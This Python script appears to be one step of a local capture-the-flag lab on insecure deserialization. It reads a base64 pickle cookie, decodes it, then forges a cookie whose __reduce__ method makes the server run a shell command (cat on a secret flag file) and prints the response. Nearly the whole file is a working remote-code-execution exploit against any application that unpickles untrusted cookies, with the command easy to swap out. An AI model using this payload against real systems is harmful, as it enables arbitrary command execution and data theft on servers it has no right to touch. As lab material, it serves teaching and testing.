"""23 Insecure deserialization: a base64 pickle cookie. __reduce__ makes unpickling call
any function we choose. LOCAL LAB ONLY."""
import base64
import pickle
import subprocess
import requests
from common import BASE, step, show, find_flag, done

s = requests.Session()
s.get(f"{BASE}/prefs")
raw = s.cookies["prefs"]
show("cookie", raw)
step("base64-decode: starts with 0x80 0x04 = pickle protocol 4")
blob = base64.b64decode(raw)
show("first bytes", blob[:24])
step("Readable class path inside the blob")
show("strings", [w for w in blob.split(b"\x94") if b"Prefs" in w or b"routes" in w])


class Exploit:
    def __reduce__(self):
        # On unpickle the server calls subprocess.check_output([...])
        return (subprocess.check_output, (["cat", "secret/deser_flag.txt"],))


evil = base64.b64encode(pickle.dumps(Exploit())).decode()
r = requests.get(f"{BASE}/prefs", cookies={"prefs": evil})
show("response", r.text)
done(find_flag(r.text))
